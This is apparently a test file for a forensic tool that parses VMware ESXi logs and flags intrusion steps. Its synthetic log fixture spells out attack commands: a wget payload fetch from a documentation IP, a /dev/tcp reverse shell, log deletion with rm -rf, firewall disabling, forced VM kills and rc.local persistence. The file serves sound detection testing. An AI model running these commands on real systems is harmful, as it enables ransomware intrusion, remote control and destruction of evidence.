"""VMware ESXi host logs. Logs here are SYNTHETIC (made-up hosts, users and commands in the documented layouts; the commands follow public
intrusion reports and were never run). A real-sample check runs when ARGUS_ESXI_SAMPLE names plaso's test_data/esxi.log (downloaded in CI
with a pinned sha256, never committed); it is compared with the count and values plaso's own ESXi parser test asserts."""
import hashlib
import os
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[2] / "packages" / "core")]
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.esxi_rules import artifact, run_esxi  # noqa: E402
from argus_core.engine.parsers import esxi as P  # noqa: E402
from argus_core.engine.results import Result  # noqa: E402


def sh(ts, cmd, user="root"):
    return f"2026-05-01T{ts}Z shell[2100]: [{user}]: {cmd}\n"


LOG = ("2026-05-01T02:00:00.000Z info hostd[2001] [Originator@6876 sub=Vimsvc.ha-eventmgr] Event 1 : User root@203.0.113.50 logged in as VMware-client/6.5.0\n"
       "2026-05-01T02:00:30.000Z info vobd[2002]: [UserLevelCorrelator] 1234us: [vob.user.ssh.enabled] SSH access has been enabled\n"
       + sh("02:01:00.000", "vim-cmd vmsvc/getallvms")
       + sh("02:01:30.000", "esxcli system settings advanced set -o /User/execInstalledOnly -i 0")
       + sh("02:02:00.000", "esxcli network firewall set --enabled false")
       + sh("02:03:00.000", "esxcli vm process kill --type=force --world-id=1001")
       + sh("02:03:20.000", "esxcli vm process kill --type=force --world-id=1002")
       + sh("02:04:00.000", "vim-cmd vmsvc/power.off 7")
       + sh("02:05:00.000", "wget http://198.51.100.20/e -O /tmp/e && chmod +x /tmp/e")
       + sh("02:06:00.000", "/tmp/e /vmfs/volumes/datastore1 --password=SECRETPASS")
       + sh("02:07:00.000", "rm -rf /var/log/*.log")
       + sh("02:07:30.000", "echo '/tmp/e &' >> /etc/rc.local.d/local.sh")
       + sh("02:07:45.000", "sh -i >& /dev/tcp/198.51.100.20/443 0>&1")
       + "2026-05-01T02:08:00.000Z info esxcli[2200]: system syslog config set --loghost=''\n"
       + "".join(f"2026-05-01T01:5{i}:00.000Z info sshd[3000]: Failed password for root from 198.51.100.99 port 5{i}000 ssh2\n" for i in range(6))
       + "[2008-05-07 09:50:04.857 'SOAP' 2260 trivia] Received soap response\nPOST /sdk HTTP/1.1\n")


def run(text):
    a = artifact(P.parse(text))
    r = Result("ok", "t")
    run_esxi(r, a, "ev", "0" * 64)
    return a, r


def rules(r):
    return sorted((i.data["rule"], i.severity) for i in r.items if i.kind == "finding")


class Detect(unittest.TestCase):
    def test_plaso_format_check(self):
        for t in (b"2024-12-12T01:44:43.728Z shell[71435]: [root]: ls -la\n", b"2024-03-12T07:48:40.079Z In(182) vmkernel: message\n",
                  b"2021-01-04T16:02:17.168Z info hostd[526501] message\n", b"<166>2019-05-21T19:27:32.479Z esxi.example Hostd: info hostd[111111] message\n",
                  b"[2008-05-07 09:50:04.857 'SOAP' 2260 trivia] message\n"):             # plaso's supported lines
            self.assertEqual(classify_head(t, len(t))["evidence_type"], "esxi_log", t)
        t = b"2026-05-01T02:00:00.000Z sshd[1]: Failed password for root from 198.51.100.1 port 1 ssh2\n2026-05-01T02:00:01.000Z crond[2]: job\n"
        self.assertNotEqual(classify_head(t, len(t))["evidence_type"], "esxi_log")      # generic daemons alone are not ESXi
        t = b"2024-12-12T01:44:43.728Z example[71435]: not an ESXi log\n"                # plaso's unsupported line
        self.assertNotEqual(classify_head(t, len(t))["evidence_type"], "esxi_log")


class Parse(unittest.TestCase):
    def test_kinds(self):
        k = P.parse(LOG)
        es = k["entries"]
        self.assertEqual((len(es), k["unmatched_lines"]), (21, 0))
        self.assertEqual((es[0]["kind"], es[0]["user"], es[0]["ip"]), ("login", "root", "203.0.113.50"))
        self.assertEqual(es[1]["kind"], "ssh_enabled")
        self.assertEqual([e["esxi_classes"] for e in es[2:13]],
                         [["recon"], ["defense_evasion"], ["defense_evasion"], ["vm_stop"], ["vm_stop"], ["vm_stop"], ["payload_on_datastore"],
                          ["payload_on_datastore"], ["log_tampering"], ["persistence"], []])
        self.assertEqual((es[12]["classes"], es[13]["kind"], es[13]["esxi_classes"]), (["reverse_shell"], "esxcli_command", ["log_tampering"]))
        self.assertNotIn("SECRETPASS", es[9]["command"])
        self.assertEqual((es[14]["kind"], es[14]["ip"]), ("login_failure", "198.51.100.99"))
        self.assertEqual((es[20]["time_zone"], es[20]["message"]), ("none", "Received soap response\nPOST /sdk HTTP/1.1"))


class Rules(unittest.TestCase):
    def test_intrusion_chain(self):
        a, r = run(LOG)
        self.assertEqual(rules(r), [("esxi_command_defense_evasion", "high"), ("esxi_command_log_tampering", "high"), ("esxi_command_payload_on_datastore", "high"),
                                    ("esxi_command_persistence", "medium"), ("esxi_command_recon", "low"), ("esxi_command_vm_stop", "high"),
                                    ("esxi_login_external", "medium"), ("esxi_login_failures", "medium"), ("esxi_mass_vm_stop", "high"),
                                    ("esxi_shell_suspicious_command", "high"), ("esxi_ssh_enabled", "medium")])
        stop = next(i for i in r.items if i.kind == "finding" and i.data["rule"] == "esxi_command_vm_stop")
        self.assertEqual((stop.data["count"], stop.basis[0].locator), (3, "line 6"))
        self.assertEqual(next(i for i in r.items if i.kind == "finding" and i.data["rule"] == "esxi_login_failures").data["count"], 6)
        kinds = [t.kind for t in r.timeline]
        self.assertEqual((kinds.count("esxi.command"), kinds.count("esxi.login"), kinds.count("esxi.ssh_enabled")), (12, 1, 1))
        self.assertTrue(any("old-format" in w for w in r.warnings))
        self.assertNotIn("SECRETPASS", repr([(i.title, i.detail, i.data) for i in r.items]))

    def test_spread_out_stops_are_not_a_burst(self):
        t = "".join(sh(f"0{h}:00:00.000", f"vim-cmd vmsvc/power.off {h}") for h in range(1, 5))
        a, r = run(t)
        self.assertNotIn("esxi_mass_vm_stop", {x[0] for x in rules(r)})

    def test_ordinary_is_quiet(self):
        t = "".join(f"2026-05-01T03:00:{i:02d}.000Z info hostd[1] [Originator@6876 sub=Vimsvc] Task Completed : haTask-{i}\n" for i in range(20))
        t += sh("03:01:00.000", "ls -la /vmfs/volumes") + "2026-05-01T03:02:00.000Z In(182) vmkernel: cpu1:2099)NetPort: enabled\n"
        a, r = run(t)
        self.assertEqual(rules(r), [])


class Catalog(unittest.TestCase):
    def test_every_esxi_class_has_a_catalogued_rule(self):
        from argus_core.engine import rule_catalog as RC
        from argus_core.engine.esxi_rules import SEV
        self.assertEqual(sorted(SEV), sorted(name for name, _ in P.ESXI_PATTERNS))
        for c in SEV:
            self.assertIsNotNone(RC.lookup(f"esxi_command_{c}"), c)


class Adversarial(unittest.TestCase):
    def test_noise_long_lines_and_continuations(self):
        t = "orphan continuation\n" + sh("04:00:00.000", "x" * 70000) + sh("04:00:01.000", "a" * 9000) + ("more\n" * 5000) + "\x00\xff\n"
        a, r = run(t)
        k = P.parse(t)
        self.assertGreaterEqual(k["unmatched_lines"], 1)
        self.assertTrue(all(len(e["message"]) <= 2000 and len(e["command"] or "") <= 303 for e in k["entries"]))


class Reference(unittest.TestCase):
    SHA256 = "9b47ea72d4e0a1ade58d89d62a5d1decaabf0d94693ffc0d651974dfde245dec"

    def test_plaso_sample(self):
        p = os.environ.get("ARGUS_ESXI_SAMPLE")
        if not p:
            self.skipTest("ARGUS_ESXI_SAMPLE not set")
        data = Path(p).read_bytes()
        self.assertEqual(hashlib.sha256(data).hexdigest(), self.SHA256)
        self.assertEqual(classify_head(data[:2048], len(data))["evidence_type"], "esxi_log")
        k = P.parse(data.decode("utf-8"))
        es = k["entries"]
        self.assertEqual((len(es), k["unmatched_lines"]), (10, 0))                                 # plaso: 10 event_data
        self.assertEqual((es[0]["component"], es[0]["message"], es[0]["pid"], es[0]["time"]), ("shell", "[root]: ls -la", 71435, "2024-12-12T01:44:43.728Z"))
        self.assertEqual((es[1]["component"], es[1]["message"], es[1]["severity"], es[1]["time"]),
                         ("vmkernel", "cpu21:2099003)<NMLX_ERR> attach failed", "In(182)", "2024-03-12T07:48:40.079Z"))
        self.assertEqual((es[2]["component"], es[2]["message"], es[2]["pid"], es[2]["severity"]),
                         ("hostd", "[Originator@6876 sub=Libs user=root] New ERROR", 526501, "info"))
        self.assertEqual((es[3]["component"], es[3]["host"], es[3]["pid"], es[3]["severity"], es[3]["priority"]), ("hostd", "esxi.example", 111111, "info", 166))
        self.assertEqual((es[9]["component"], es[9]["message"], es[9]["pid"], es[9]["severity"], es[9]["time"], es[9]["time_zone"]),
                         ("SOAP", "Received soap response\nPOST /sdk HTTP/1.1", 2260, "trivia", "2008-05-07T09:50:04.857", "none"))
        r = Result("ok", "t")
        run_esxi(r, artifact(k), "ev", "0" * 64)
        self.assertEqual(rules(r), [("esxi_ssh_enabled", "medium")])                               # the sample's vobd line says SSH access was enabled


if __name__ == "__main__":
    unittest.main()
